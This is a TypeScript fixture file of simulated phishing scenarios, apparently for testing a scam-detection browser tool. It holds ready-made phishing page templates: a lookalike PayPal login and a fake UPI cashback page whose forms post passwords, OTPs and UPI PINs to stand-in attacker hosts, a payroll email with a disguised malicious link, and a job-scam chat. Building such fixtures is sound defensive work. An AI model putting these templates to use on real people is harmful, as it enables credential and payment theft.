import type { ScenarioDefinition } from './types';

export const SCENARIOS: ScenarioDefinition[] = [
  {
    id: 'fake-bank-login',
    title: 'Fake PayPal Security Login',
    shortTitle: '1. Fake Login',
    badge: 'HIGH RISK',
    virtualUrl: 'https://paypa1-secure-verify.xyz/signin?token=sess_99812secret',
    isMessageContainer: false,
    description:
      'Lookalike domain ("paypa1"), artificial 2-hour suspension fear, and a cross-origin password/OTP form.',
    expectedLevel: 'high',
    html: `
      <div class="sim-page sim-bank">
        <div class="sim-alert-strip">
          <strong>Security Notice:</strong> Unauthorized login detected. Your account will be suspended within 2 hours unless you verify immediately.
        </div>
        <div class="sim-card">
          <div class="sim-brand">PayPa1 Security Center</div>
          <h2>Confirm Your Account Credentials</h2>
          <p class="sim-muted">
            To prevent permanent lock, confirm your password and security code below. Need help? Contact support@paypa1-secure-verify.xyz.
          </p>
          <form action="https://collect-creds.attacker-host.top/submit" method="POST" class="sim-form">
            <label>Account Email
              <input type="email" name="email" value="alex.morgan@example.com" />
            </label>
            <label>Password
              <input type="password" name="password" placeholder="Enter your password" value="demo-secret-123" />
            </label>
            <label>6-Digit Security OTP
              <input type="text" name="otp" placeholder="Enter OTP code" />
            </label>
            <button type="submit" class="sim-btn sim-btn-primary">Verify Now &amp; Unlock</button>
          </form>
        </div>
      </div>
    `,
  },
  {
    id: 'fake-upi-offer',
    title: 'Fake UPI Cashback Prize',
    shortTitle: '2. Fake UPI Offer',
    badge: 'HIGH RISK',
    virtualUrl: 'https://paytm-rewards-claim.win/bonus?auth=demo99',
    isMessageContainer: false,
    description:
      'Impersonates Paytm rewards, manufactures urgency, and tricks users into entering a UPI PIN to "receive" money.',
    expectedLevel: 'high',
    html: `
      <div class="sim-page sim-upi">
        <div class="sim-card sim-card-offer">
          <div class="sim-pill">LIMITED TIME REWARD</div>
          <h2>Congratulations, you won ₹5,000 Instant Cashback!</h2>
          <p>
            Your festive cashback reward expires today. Enter your UPI PIN to receive the payout directly to your bank account, or pay ₹1 verification fee to unlock instant cashback.
          </p>
          <form action="https://upi-drain.collect-now.click/claim" method="POST" class="sim-form">
            <label>UPI ID / Mobile
              <input type="text" name="upi_id" value="9876543210@okaxis" />
            </label>
            <label>Enter UPI PIN to Receive ₹5,000
              <input type="password" name="upi_pin" placeholder="4 or 6 digit UPI PIN" />
            </label>
            <button type="submit" class="sim-btn sim-btn-gold">Claim ₹5,000 Reward</button>
          </form>
          <p class="sim-tiny">Helpline: +91 98765 43210 · Offer ends in 04:19 minutes</p>
        </div>
      </div>
    `,
  },
  {
    id: 'webmail-phishing',
    title: 'Webmail HR Phishing Email',
    shortTitle: '3. Webmail Phish',
    badge: 'HIGH RISK',
    virtualUrl: 'https://mail.google.com/mail/u/0/#inbox/FMfcgzGxS9',
    isMessageContainer: true,
    description:
      'Runs inside a trusted webmail domain; detects HR impersonation and a link whose text hides a Russian phishing URL.',
    expectedLevel: 'high',
    html: `
      <div class="sim-page sim-webmail">
        <div class="sim-mail-chrome">
          <span>Trusted Host: mail.google.com</span>
          <span>Inbox (1 unread)</span>
        </div>
        <div class="sim-mail-body" data-pagerisk-message="true">
          <div class="sim-mail-header">
            <h3>[URGENT] Mandatory Employee Payroll Re-Verification</h3>
            <div class="sim-muted">From: HR Payroll &lt;payroll-notice@company-helpdesk.top&gt; · To: employee@company.com</div>
          </div>
          <p>
            This is a final warning from the HR Payroll and IT Security Desk. Immediate action required: your salary disbursement will be suspended within 2 hours due to incomplete KYC verification.
          </p>
          <p>
            Please confirm your login credentials immediately at our official portal:
            <a href="https://sso-auth-reset.ru.com/login" class="sim-link">https://portal.company-sso.com/payroll-verify</a>
          </p>
          <p class="sim-muted">Do not ignore this mandatory payroll update.</p>
        </div>
      </div>
    `,
  },
  {
    id: 'scam-job-chat',
    title: 'Scam Job / WhatsApp Thread',
    shortTitle: '4. Scam Chat',
    badge: 'HIGH RISK',
    virtualUrl: 'https://web.whatsapp.com/',
    isMessageContainer: true,
    description:
      'Social-engineering chat promising ₹4,500/day, pushing a registration fee and asking to share a 6-digit OTP.',
    expectedLevel: 'high',
    html: `
      <div class="sim-page sim-chat">
        <div class="sim-chat-header">
          <strong>Unknown Recruiter (+91 98112 22334)</strong>
          <span class="sim-muted">Trusted Host: web.whatsapp.com</span>
        </div>
        <div class="sim-chat-thread" data-pagerisk-message="true">
          <div class="sim-bubble">
            Hello! We reviewed your profile for a remote part-time rating role with guaranteed earnings of ₹4,500/day from home.
          </div>
          <div class="sim-bubble">
            To activate your payout wallet, pay a refundable ₹1,000 registration fee and share your 6-digit OTP verification code here immediately. Do not skip OTP verification!
          </div>
          <div class="sim-bubble">
            Complete onboarding on our payout desk:
            <a href="https://job-payout-desk.click/join?ref=wa" class="sim-link">Claim Onboarding Slot</a>
          </div>
        </div>
      </div>
    `,
  },
  {
    id: 'safe-control',
    title: 'Legitimate Developer Login',
    shortTitle: '5. Safe Control',
    badge: 'SAFE',
    virtualUrl: 'https://github.com/login',
    isMessageContainer: false,
    description:
      'Clean official login page with same-origin HTTPS form and zero urgency or deceptive links. Must remain silent.',
    expectedLevel: 'safe',
    html: `
      <div class="sim-page sim-safe">
        <div class="sim-card">
          <div class="sim-brand">GitHub Developer Portal</div>
          <h2>Sign in to your account</h2>
          <p class="sim-muted">
            Access your repositories, issues, and code reviews. Need documentation?
            <a href="https://docs.github.com/en/authentication" class="sim-link">Read authentication docs</a>.
          </p>
          <form action="https://github.com/session" method="POST" class="sim-form">
            <label>Username or email address
              <input type="text" name="login" placeholder="octocat" />
            </label>
            <label>Password
              <input type="password" name="password" placeholder="Enter password" />
            </label>
            <button type="submit" class="sim-btn sim-btn-safe">Sign in</button>
          </form>
        </div>
      </div>
    `,
  },
];
